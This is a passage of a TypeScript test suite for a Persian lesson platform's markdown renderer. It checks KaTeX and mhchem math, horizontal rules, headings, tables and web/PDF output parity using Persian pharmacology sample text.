            contentMarkdown: "متن ۲",
          },
        ],
      });

      expect(chapterHtml).toContain('<div class="session-number-badge">۱</div>');
      expect(chapterHtml).toContain('<div class="session-number-badge">۲</div>');
      expect(chapterHtml).not.toContain('<div class="session-number-badge">۱۰</div>');
      expect(chapterHtml).not.toContain('<div class="session-number-badge">۱۱</div>');
    });

    describe("Math Display Scoping & RTL Regression Prevention (Bugfix)", () => {
      it("1. correctly renders single-line display math inside a list without breaking list item scoping", () => {
        const md = `
- **رتبه بندی نسبی:**
  $$\\text{Nail} \\ll \\text{Palm/Sole}$$
- آیتم بعدی در لیست اصلی
        `.trim();

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        const listItems = doc.querySelectorAll("ul.content-ul > li");
        expect(listItems).toHaveLength(2);

        // 1. Math formula strictly belongs to the first list item
        expect(listItems[0].querySelector(".katex-display")).not.toBeNull();

        // 2. Subsequent list item is an independent sibling, completely outside KaTeX
        expect(listItems[1].querySelector(".katex-display")).toBeNull();
        expect(listItems[1].textContent?.trim()).toBe("آیتم بعدی در لیست اصلی");
        expect(doc.querySelector("annotation")?.textContent ?? "").not.toContain("آیتم بعدی");
      });

      it("2. correctly renders single-line display math inside nested lists while preserving hierarchy", () => {
        const md = `
* سطح اول
  * سطح دوم آیتم ۱
    $$\\text{Child} = \\text{Parent} \\times 2$$
    توضیحات تکمیلی سطح دوم
  * سطح دوم آیتم ۲
* سطح اول آیتم بعدی
        `.trim();

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        const rootUl = doc.querySelector("ul.content-ul");
        expect(rootUl).not.toBeNull();
        const topLevelLis = rootUl!.children;
        expect(topLevelLis).toHaveLength(2);

        // First top level li has nested ul with 2 items
        const nestedUl = topLevelLis[0].querySelector("ul");
        expect(nestedUl).not.toBeNull();
        const nestedLis = nestedUl!.children;
        expect(nestedLis).toHaveLength(2);

        // Nested li 1 contains the formula and the follow-up text
        expect(nestedLis[0].querySelector(".katex-display")).not.toBeNull();
        expect(nestedLis[0].textContent).toContain("توضیحات تکمیلی سطح دوم");

        // Nested li 2 is sibling, contains no katex
        expect(nestedLis[1].querySelector(".katex-display")).toBeNull();
        expect(nestedLis[1].textContent?.trim()).toBe("سطح دوم آیتم ۲");

        // Top level li 2 is sibling, contains no katex
        expect(topLevelLis[1].querySelector(".katex-display")).toBeNull();
        expect(topLevelLis[1].textContent?.trim()).toBe("سطح اول آیتم بعدی");

        // Ensure no subsequent Persian text is inside annotations
        expect(doc.querySelector("annotation")?.textContent ?? "").not.toContain("توضیحات تکمیلی");
        expect(doc.querySelector("annotation")?.textContent ?? "").not.toContain("سطح اول آیتم بعدی");
      });

      it("3. correctly renders single-line display math outside any list", () => {
        const md = `
مقدمه قبل از معادله:

$$E = mc^2$$

متن تشریحی پاراگراف بعد از فرمول.
        `.trim();

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        expect(doc.querySelector(".katex-display")).not.toBeNull();
        const pElements = doc.querySelectorAll("p.content-p");
        expect(pElements.length).toBeGreaterThanOrEqual(2);
        expect(pElements[pElements.length - 1].textContent?.trim()).toBe("متن تشریحی پاراگراف بعد از فرمول.");
        expect(doc.querySelector("annotation")?.textContent ?? "").not.toContain("متن تشریحی");
      });

      it("4. correctly renders multiline display math without interference", () => {
        const md = `
معادلات سیستم:

$$
\\begin{aligned}
A &= B + C \\\\
D &= E + F
\\end{aligned}
$$

پاراگراف فارسی پس از فرمول چندخطی.
        `.trim();

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        const katexEl = doc.querySelector(".katex-display");
        expect(katexEl).not.toBeNull();
        const pElements = doc.querySelectorAll("p.content-p");
        expect(pElements.length).toBeGreaterThanOrEqual(2);
        const nextP = pElements[pElements.length - 1];
        expect(nextP.textContent?.trim()).toBe("پاراگراف فارسی پس از فرمول چندخطی.");
        expect(katexEl!.contains(nextP)).toBe(false);
        expect(doc.querySelector("annotation")?.textContent ?? "").not.toContain("پاراگراف فارسی");
      });

      it("5. structurally verifies that formula in list item preserves DOM hierarchy and keeps Persian text and callouts outside KaTeX", () => {
        const md = `
- **رتبه بندی نسبی نفوذپذیری منطقه‌ای (از کمترین به بیشترین):**
  $$\\text{Nail} \\ll \\text{Palm/Sole} < \\text{Trunk/Extremities} < \\text{Face/Scalp} \\ll \\text{Scrotum}$$
- به عنوان مثال، پوست پیشانی و گونه‌ها به دلیل داشتن عروق فراوان دارو جذب می‌کنند.

> **برای فهم بهتر:** انتخاب پتانسیل استروئید موضعی باید بر اساس سایت آناتومیک انجام شود.
        `.trim();

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        // Root ul has exactly 2 li elements
        const lis = doc.querySelectorAll("ul.content-ul > li");
        expect(lis).toHaveLength(2);

        // First li contains the display math
        expect(lis[0].querySelector(".katex-display")).not.toBeNull();

        // Second li is an independent sibling list item
        expect(lis[1].querySelector(".katex-display")).toBeNull();
        expect(lis[1].textContent).toContain("به عنوان مثال، پوست پیشانی و گونه‌ها");

        // Callout is an independent sibling in root document, NOT inside ul or katex
        const callout = doc.querySelector(".callout.callout-understanding");
        expect(callout).not.toBeNull();
        expect(doc.querySelector("ul.content-ul")!.contains(callout!)).toBe(false);
        expect(lis[0].contains(callout!)).toBe(false);

        // Thoroughly check: NO KaTeX element or annotation contains ANY Persian text
        const allKatexElements = doc.querySelectorAll(".katex, .katex-display, annotation");
        for (const el of Array.from(allKatexElements)) {
          expect(el.textContent).not.toContain("پوست پیشانی");
          expect(el.textContent).not.toContain("برای فهم بهتر");
          expect(el.textContent).not.toContain("استروئید");
        }
      });

      it("6. applies defensive max-width and overflow-x: auto styling to .katex-display container", () => {
        const lessonHtml = renderLessonPdfHtml({
          title: "فرمول طولانی",
          contentMarkdown: "$$\\text{A} + \\text{B} + \\text{C} + \\text{D} + \\text{E} + \\text{F} + \\text{G} + \\text{H} + \\text{I} + \\text{J} + \\text{K}$$",
        });

        expect(lessonHtml).toContain(".katex-display {");
        expect(lessonHtml).toContain("max-width: 100%;");
        expect(lessonHtml).toContain("overflow-x: auto;");
        expect(lessonHtml).toContain("box-sizing: border-box;");
        // Ensure no overflow-x: hidden is used for math display
        expect(lessonHtml).not.toContain("overflow-x: hidden !important;\n      page-break-inside: avoid;");
      });
    });

    describe("Math, KaTeX, mhchem, and Unicode Mathematical Symbols Regression (PDF)", () => {
      it("1. inlines KaTeX CSS and base64 woff2 fonts reliably without unreplaced font URLs", () => {
        const css = getInlinedKatexCss();
        expect(css.length).toBeGreaterThan(50000);
        expect(css).toContain("data:font/woff2;base64,");
        expect(css).not.toMatch(/url\((['"]?)fonts\//);
      });

      it("2. omits .katex-mathml and <math> so symbols like $M$ and $S$ never duplicate as (𝑀M) or (𝑆S)", () => {
        const html = markdownToSafeHtml("مقدار ماده ای ($M$) که از واحد سطح مقطع ($S$) عبور می‌کند.");
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        expect(doc.querySelectorAll(".katex-mathml")).toHaveLength(0);
        expect(doc.querySelectorAll("math")).toHaveLength(0);
        expect(doc.querySelectorAll(".katex-html")).toHaveLength(2);
        expect(doc.body.textContent).not.toContain("𝑀M");
        expect(doc.body.textContent).not.toContain("𝑆S");
      });

      it("3. renders mhchem chemical formulas and reactions (\\ce{H2O}) without KaTeX error styling", () => {
        const html = markdownToSafeHtml("آب با فرمول $\\ce{H2O}$ و واکنش $\\ce{2H2 + O2 -> 2H2O}$ تولید می‌شود.");
        expect(html).not.toContain("#cc0000");
        expect(html).not.toContain("\\ce");
        expect(html).toContain("katex-html");
      });

      it("4. preserves direct Unicode Mathematical Alphanumeric Symbols (𝑀, 𝑆, 𝐹) and includes math font fallbacks", () => {
        const html = renderLessonPdfHtml({
          title: "نمادهای ریاضی یونیکد",
          contentMarkdown: "نمادهای مستقیم 𝑀، 𝑆 و 𝐹 در کنار $F = m \\cdot a$ و $\\alpha, \\beta, \\mu, \\Delta$.",
        });

        expect(html).toContain("𝑀");
        expect(html).toContain("𝑆");
        expect(html).toContain("𝐹");
        expect(html).toContain("Noto Sans Math");
        expect(html).toContain("STIX Two Math");
      });

      it("5. generates a real PDF containing Persian text, inline/block formulas, fractions, powers, Greek symbols, mhchem, and Unicode math symbols", async () => {
        const pdfBuffer = await defaultPdfGenerationService.generateLessonPdf({
          title: "تست جامع فرمول‌های علمی و شیمیایی",
          courseName: "شیمی و فیزیک پزشکی",
          contentMarkdown: [
            "مقدار ماده ای ($M$) که از واحد سطح مقطع ($S$) عبور می‌کند.",
            "",
            "قانون دوم نیوتن: $F = m \\cdot a$ و کسر و توان: $\\frac{x^2 + y^3}{\\sqrt{z}}$.",
            "",
            "نمادهای یونانی: $\\alpha$، $\\beta$، $\\mu$ و $\\Delta$ در یک پاراگراف فارسی.",
            "",
            "فرمول شیمیایی $\\ce{H2O}$ و واکنش شیمیایی $\\ce{2H2 + O2 -> 2H2O}$.",
            "",
            "نمادهای مستقیم یونیکد: 𝑀، 𝑆 و 𝐹.",
            "",
            "$$E = m c^2 + \\frac{1}{2} m v^2$$",
          ].join("\n"),
        });

        expect(Buffer.isBuffer(pdfBuffer)).toBe(true);
        expect(pdfBuffer.length).toBeGreaterThan(5000);
        expect(pdfBuffer.subarray(0, 5).toString("utf-8")).toBe("%PDF-");
      });
    });

    describe("Markdown Headings & Horizontal Rules Regression (HTML & PDF)", () => {
      it("1. converts glued divider + heading (---### ۱. مقدمه‌ای) into a proper h3 without raw markers", () => {
        const html = markdownToSafeHtml("---### ۱. مقدمه‌ای");
        const dom = new JSDOM(html);
        const h3 = dom.window.document.querySelector("h3.content-h3");

        expect(h3).not.toBeNull();
        expect(h3?.textContent).toBe("۱. مقدمه‌ای");
        expect(html).not.toContain("---###");
        expect(html).not.toContain("###");
      });

      it("2. renders standard heading (### ۱. مقدمه‌ای) as h3.content-h3", () => {
        const html = markdownToSafeHtml("### ۱. مقدمه‌ای");
        const dom = new JSDOM(html);
        const h3 = dom.window.document.querySelector("h3.content-h3");

        expect(h3).not.toBeNull();
        expect(h3?.textContent).toBe("۱. مقدمه‌ای");
      });

      it("3. renders standalone ------- (including indented or with trailing ZWNJ) as hr.content-hr", () => {
        const html = markdownToSafeHtml("پاراگراف اول\n\n-------\n\n    -------\n\n-------\u200c\n\nپاراگراف دوم");
        const dom = new JSDOM(html);
        const hrs = dom.window.document.querySelectorAll("hr.content-hr");

        expect(hrs).toHaveLength(3);
        expect(dom.window.document.body.textContent).not.toContain("-------");
        expect(dom.window.document.querySelectorAll("pre")).toHaveLength(0);
      });

      it("4. renders valid --- between two paragraphs as hr.content-hr", () => {
        const html = markdownToSafeHtml("پاراگراف اول\n\n---\n\nپاراگراف دوم");
        const dom = new JSDOM(html);

        expect(dom.window.document.querySelectorAll("hr.content-hr")).toHaveLength(1);
        expect(dom.window.document.querySelectorAll("p.content-p")).toHaveLength(2);
        expect(dom.window.document.body.textContent).not.toContain("---");
      });

      it("5. preserves hyphens and dashes inside normal prose without turning them into hr", () => {
        const text = "این یک خط تیره - در متن عادی، بازه 10-20 و مکانیسم اثر دارو -- است.";
        const html = markdownToSafeHtml(text);
        const dom = new JSDOM(html);

        expect(dom.window.document.querySelectorAll("hr")).toHaveLength(0);
        expect(dom.window.document.querySelector("p.content-p")?.textContent).toBe(text);
      });

      it("6. strictly preserves ---### and ------- inside fenced and inline code blocks", () => {
        const md = [
          "```markdown",
          "---### ۱. مقدمه‌ای",
          "-------",
          "---",
          "```",
          "",
          "کد خطی `---### نمونه` و `-------` باید دست‌نخورده بماند.",
        ].join("\n");

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const codeBlock = dom.window.document.querySelector("pre.content-code-block code");

        expect(dom.window.document.querySelectorAll("hr")).toHaveLength(0);
        expect(dom.window.document.querySelectorAll("h3")).toHaveLength(0);
        expect(codeBlock?.textContent).toContain("---### ۱. مقدمه‌ای");
        expect(codeBlock?.textContent).toContain("-------");
        expect(html).toContain("---### نمونه");
      });

      it("7. renders Persian and English headings (including glued variants) properly", () => {
        const md = [
          "# عنوان اصلی فارسی",
          "## English Subheading",
          "---### بخش سوم فارسی",
          "----## English Glued Section",
        ].join("\n\n");

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        expect(doc.querySelector("h1.content-h1")?.textContent).toBe("عنوان اصلی فارسی");
        expect(Array.from(doc.querySelectorAll("h2.content-h2")).map((el) => el.textContent)).toEqual([
          "English Subheading",
          "English Glued Section",
        ]);
        expect(doc.querySelector("h3.content-h3")?.textContent).toBe("بخش سوم فارسی");
        expect(doc.body.textContent).not.toContain("---###");
        expect(doc.body.textContent).not.toContain("----##");
      });

      it("8. renders combined glued heading, GFM table, horizontal rule, and LaTeX math cleanly", () => {
        const md = [
          "---### ۱. جدول و فرمول دارویی",
          "",
          "| دارو | نیمه‌عمر |",
          "|---|---|",
          "| متفورمین | $t_{1/2} = 6.2\\text{ h}$ |",
          "",
          "-------",
          "",
          "$$CL = \\frac{0.693 \\cdot V_d}{t_{1/2}}$$",
        ].join("\n");

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        expect(doc.querySelector("h3.content-h3")?.textContent).toBe("۱. جدول و فرمول دارویی");
        expect(doc.querySelectorAll("table.content-table")).toHaveLength(1);
        expect(doc.querySelectorAll("hr.content-hr")).toHaveLength(1);
        expect(doc.querySelectorAll(".katex-display")).toHaveLength(1);
        expect(doc.body.textContent).not.toContain("---###");
        expect(doc.body.textContent).not.toContain("-------");
      });

      it("9. generates a real PDF without raw ---### or ------- markdown markers in extracted PDF text", async () => {
        const pdfBuffer = await defaultPdfGenerationService.generateLessonPdf({
          title: "آزمون رگرسیون مارک‌داون در PDF",
          courseName: "فارماکولوژی بالینی",
          contentMarkdown: [
            "---### ۱. مقدمه‌ای",
            "",
            "پاراگراف اول با خط تیره - و بازه 10-20.",
            "",
            "-------",
            "",
            "پاراگراف دوم پس از جداکننده.",
            "",
            "---",
            "",
            "### ۲. جدول و فرمول",
            "",
            "| شاخص | مقدار |",
            "|---|---|",
            "| غلظت | $C_{max}$ |",
            "",
            "$$E = mc^2$$",
          ].join("\n"),
        });

        expect(Buffer.isBuffer(pdfBuffer)).toBe(true);
        expect(pdfBuffer.subarray(0, 5).toString("utf-8")).toBe("%PDF-");

        const extracted = extractPdfText(pdfBuffer);
        const extractedText = extracted.pages.map((p) => p.rawText).join("\n");
        expect(extractedText).not.toContain("---###");
        expect(extractedText).not.toContain("-------");
        expect(extractedText).not.toMatch(/(?:^|\s)###(?:\s|$)/);
      });

      it("10. converts n---, ---_---, and ---___--- to <hr> in HTML and omits raw markers in PDF while preserving code, math, and identifiers", async () => {
        const md = [
          "پاراگراف اول با n-hexane و var_name---value.",
          "",
          "n---",
          "",
          "پاراگراف دوم.",
          "",
          "---_---",
          "",
          "پاراگراف سوم.",
          "",
          "---___---",
          "",
          "پاراگراف چهارم با --- و ___ و *** استاندارد:",
          "",
          "---",
          "",
          "___",
          "",
          "***",
          "",
          "```text",
          "n---",
          "---_---",
          "```",
          "",
          "کد خطی `n---` و `---_---` و فرمول $x_{n} - y$.",
        ].join("\n");

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        expect(doc.querySelectorAll("hr.content-hr")).toHaveLength(6);
        expect(doc.querySelector("pre.content-code-block code")?.textContent).toContain("n---");
        expect(doc.querySelector("pre.content-code-block code")?.textContent).toContain("---_---");
        expect(html).toContain("n-hexane");
        expect(html).toContain("var_name---value");

        const pdfBuffer = await defaultPdfGenerationService.generateLessonPdf({
          title: "آزمون رگرسیون جداکننده‌های معیوب در PDF",
          courseName: "شیمی دارویی",
          contentMarkdown: [
            "پاراگراف اول با n-hexane و var_name---value.",
            "",
            "n---",
            "",
            "پاراگراف دوم.",
            "",
            "---_---",
            "",
            "پاراگراف سوم.",
            "",
            "---___---",
            "",
            "پاراگراف چهارم.",
          ].join("\n"),
        });

        expect(Buffer.isBuffer(pdfBuffer)).toBe(true);
        expect(pdfBuffer.subarray(0, 5).toString("utf-8")).toBe("%PDF-");
        const extracted = extractPdfText(pdfBuffer);
        const extractedText = extracted.pages.map((p) => p.rawText).join("\n");
        expect(extractedText).not.toContain("n---");
        expect(extractedText).not.toContain("---_---");
        expect(extractedText).not.toContain("---___---");
      });

      it("11. maintains semantic parity between Web ReactMarkdown and PDF markdownToSafeHtml for horizontal rules, headings, tables, code, and math", async () => {
        const React = await import("react");
        const ReactDOMServer = await import("react-dom/server");
        const { default: ReactMarkdown } = await import("react-markdown");
        const { default: remarkGfm } = await import("remark-gfm");
        const { default: remarkMath } = await import("remark-math");
        const { default: rehypeKatex } = await import("rehype-katex");
        const { normalizeRichContent, remarkLessonCallouts } = await import("@avana/domain");

        const sample = [
          "پاراگراف فارسی با English text",
          "---",
          "پاراگراف دوم",
          "",
          "---",
          "## تیتر بخش",
          "",
          "    ***",
          "",
          "\u200C___\u200F",
          "",
          "---",
          "---",
          "",
          "| دارو | دوز |",
          "| --- | --- |",
          "| Aspirin | 81 mg |",
          "",
          "```markdown",
          "پاراگراف داخل کد",
          "---",
          "```",
          "",
          "$$E = mc^2$$",
        ].join("\n");

        const pdfHtml = markdownToSafeHtml(sample);
        const webNormalized = normalizeRichContent(sample);
        const webHtml = ReactDOMServer.renderToStaticMarkup(
          React.createElement(ReactMarkdown as any, {
            remarkPlugins: [remarkGfm, remarkMath, remarkLessonCallouts],
            rehypePlugins: [[rehypeKatex, { throwOnError: false, strict: false }]],
            children: webNormalized,
          }),
        );

        const pdfDoc = new JSDOM(pdfHtml).window.document;
        const webDoc = new JSDOM(webHtml).window.document;

        expect(pdfDoc.querySelectorAll("hr")).toHaveLength(webDoc.querySelectorAll("hr").length);
        expect(pdfDoc.querySelectorAll("hr")).toHaveLength(5);
        expect(pdfDoc.querySelectorAll("h2")).toHaveLength(webDoc.querySelectorAll("h2").length);
        expect(pdfDoc.querySelectorAll("h2")).toHaveLength(1);
        expect(pdfDoc.querySelectorAll("table")).toHaveLength(webDoc.querySelectorAll("table").length);
        expect(pdfDoc.querySelectorAll("pre")).toHaveLength(webDoc.querySelectorAll("pre").length);
        expect(pdfDoc.querySelectorAll(".katex-display")).toHaveLength(
          webDoc.querySelectorAll(".katex-display").length,
        );
      });

      it("12. renders all 10 required KaTeX formula categories (fractions, nested, radicals, integral/sigma, sub+sup, mhchem, wide, inline Persian, display, table) in HTML & real PDF without errors", async () => {
        const md = [
          "$$\\frac{a}{b}$$",
          "",
          "$$\\frac{1}{1+\\frac{a}{b}}$$",
          "",
          "$$\\sqrt{x^2+y^2}$$",
          "",
          "$$\\int_0^\\infty e^{-x^2}\\,dx = \\sum_{n=0}^{\\infty} \\frac{(-1)^n}{n!(2n+1)}$$",
          "",
          "$$x_{i,j}^{n+1} + C_{\\max}^{2+}$$",
          "",
          "$$\\ce{H2O + CO2 <=> H2CO3}$$",
          "",
          "$$\\text{CL}_{\\text{total}} = \\frac{k_1 \\cdot V_1 + k_2 \\cdot V_2 + k_3 \\cdot V_3 + k_4 \\cdot V_4 + k_5 \\cdot V_5 + k_6 \\cdot V_6 + k_7 \\cdot V_7}{1 + K_a \\cdot C_1 + K_b \\cdot C_2 + K_c \\cdot C_3 + K_d \\cdot C_4 + K_e \\cdot C_5}$$",
          "",
          "در متن فارسی فرمول خطی $\\frac{C_0}{2}$ و $t_{1/2}$ قرار دارد.",
          "",
          "| دارو | فرمول |",
          "| --- | --- |",
          "| متفورمین | $t_{1/2} = \\frac{0.693 \\cdot V_d}{CL}$ |",
        ].join("\n");

        const html = markdownToSafeHtml(md);
        const dom = new JSDOM(html);
        const doc = dom.window.document;

        expect(doc.querySelectorAll(".katex-error")).toHaveLength(0);
        expect(doc.querySelectorAll(".katex-display")).toHaveLength(7);
        expect(doc.querySelectorAll(".mfrac").length).toBeGreaterThanOrEqual(7);
        expect(doc.querySelectorAll(".sqrt").length).toBeGreaterThanOrEqual(1);
        expect(doc.querySelectorAll("table .katex")).toHaveLength(1);

        const pdfBuffer = await defaultPdfGenerationService.generateLessonPdf({
          title: "آزمون ماتریس فرمول‌های ریاضی و شیمیایی",
          courseName: "فارماکوکینتیک",
          contentMarkdown: md,
        });
        expect(Buffer.isBuffer(pdfBuffer)).toBe(true);
        expect(pdfBuffer.subarray(0, 5).toString("utf-8")).toBe("%PDF-");
      });

      it("13. renders multi-page table with thead header repetition, blockquote HR, and clean PDF borders", async () => {
        const rows = Array.from({ length: 42 }, (_, i) => `| داروی شماره ${i + 1} | دوز ${i + 10} mg | $C_{max} = ${i + 1}$ |`).join("\n");
        const md = [
          "جدول طولانی چندصفحه‌ای:",
          "",
          "| نام دارو | دوز استاندارد | فرمول |",
          "| --- | --- | --- |",
          rows,
          "",
          "---",
          "",
          "> نقل‌قول قبل از خط جداکننده",
          "> ---",
          "> ادامه نقل‌قول",
        ].join("\n");

        const html = renderLessonPdfHtml({
          title: "آزمون جدول چندصفحه‌ای و خط نقل‌قول",
          courseName: "فارماکولوژی",
          contentMarkdown: md,
        });

        expect(html).toContain("display: table-header-group;");
        expect(html).toContain("@media print {\n      .table-container {\n        overflow-x: visible !important;\n      }\n    }");

        const dom = new JSDOM(html);
        const doc = dom.window.document;
        expect(doc.querySelectorAll("table.content-table tbody tr")).toHaveLength(42);
        expect(doc.querySelectorAll("blockquote.content-blockquote hr.content-hr")).toHaveLength(1);
        expect(doc.querySelectorAll("hr.content-hr")).toHaveLength(2);

        const pdfBuffer = await defaultPdfGenerationService.generateLessonPdf({
          title: "آزمون جدول چندصفحه‌ای و خط نقل‌قول",
          courseName: "فارماکولوژی",
          contentMarkdown: md,
        });
        expect(Buffer.isBuffer(pdfBuffer)).toBe(true);
        expect(pdfBuffer.subarray(0, 5).toString("utf-8")).toBe("%PDF-");
        const extracted = extractPdfText(pdfBuffer);
        expect(extracted.pages.length).toBeGreaterThanOrEqual(3);
      });

      it("14. comprehensive Phase 4 regression & Web/PDF parity across headings, Persian/English, HR, blockquote, RTL/LTR tables, LaTeX, mhchem, lists, code, and line breaks", async () => {
        const React = await import("react");
        const ReactDOMServer = await import("react-dom/server");
        const { default: ReactMarkdown } = await import("react-markdown");
        const { default: remarkGfm } = await import("remark-gfm");
        const { default: remarkMath } = await import("remark-math");
        const { default: rehypeKatex } = await import("rehype-katex");
        const { normalizeRichContent, remarkLessonCallouts } = await import("@avana/domain");

        const comprehensiveMd = [
          "# تیتر اصلی درسنامه",
          "",
          "## بخش اول: Clinical Pharmacology",
          "",
          "این متن فارسی با کلمات English ترکیب شده است.",
          "این خط دوم با شکست خط عمدی  ",
          "و ادامه در خط سوم است.",
          "",
          "---",
          "",
          "> **نکته بالینی:** دوز دارو باید بر اساس کلیرانس کلیوی تنظیم شود.",
          "> ---",
          "> ادامه نقل‌قول پس از جداکننده.",
          "",
          "| دارو | دوز |",
          "| --- | --- |",
          "| متفورمین | 500 mg |",
          "",
          "| Drug | Dose |",
          "| :--- | :--- |",
          "| Aspirin | 81 mg |",
          "",
          "1. مورد شماره‌دار اول",
          "2. مورد شماره‌دار دوم",
          "",
          "- مورد بولت‌دار اول",
          "- مورد بولت‌دار دوم",
          "",
          "فرمول شیمیایی $\\ce{H2O}$ و معادله:",
          "",
          "$$CL = \\frac{0.693 \\cdot V_d}{t_{1/2}}$$",
          "",
          "```ts",
          "const dose = 500;",
          "// --- inside code ---",
          "```",
        ].join("\n");

        const pdfHtml = renderLessonPdfHtml({
          title: "آزمون جامع فاز ۴",
          contentMarkdown: comprehensiveMd,
        });
        expect(pdfHtml).toContain("white-space: pre-line;");
        expect(pdfHtml).toContain("white-space: normal;");

        const pdfBodyHtml = markdownToSafeHtml(comprehensiveMd);
        const webNormalized = normalizeRichContent(comprehensiveMd);
        const webHtml = ReactDOMServer.renderToStaticMarkup(
          React.createElement(ReactMarkdown as any, {
            remarkPlugins: [remarkGfm, remarkMath, remarkLessonCallouts],
            rehypePlugins: [[rehypeKatex, { throwOnError: false, strict: false }]],
            children: webNormalized,
          }),
        );

        const pdfDoc = new JSDOM(pdfBodyHtml).window.document;
        const webDoc = new JSDOM(webHtml).window.document;

        expect(pdfDoc.querySelectorAll("h1")).toHaveLength(webDoc.querySelectorAll("h1").length);
        expect(pdfDoc.querySelectorAll("h2")).toHaveLength(webDoc.querySelectorAll("h2").length);
        expect(pdfDoc.querySelectorAll("hr")).toHaveLength(webDoc.querySelectorAll("hr").length);
        expect(pdfDoc.querySelectorAll("table")).toHaveLength(webDoc.querySelectorAll("table").length);
        expect(pdfDoc.querySelectorAll("ol")).toHaveLength(webDoc.querySelectorAll("ol").length);
        expect(pdfDoc.querySelectorAll("ul")).toHaveLength(webDoc.querySelectorAll("ul").length);
        expect(pdfDoc.querySelectorAll("pre")).toHaveLength(webDoc.querySelectorAll("pre").length);
        expect(pdfDoc.querySelectorAll("br")).toHaveLength(webDoc.querySelectorAll("br").length);
        expect(pdfDoc.querySelectorAll(".katex-display")).toHaveLength(
          webDoc.querySelectorAll(".katex-display").length,
        );
        expect(pdfDoc.querySelectorAll(".katex-error")).toHaveLength(0);
      });
    });
  });
});

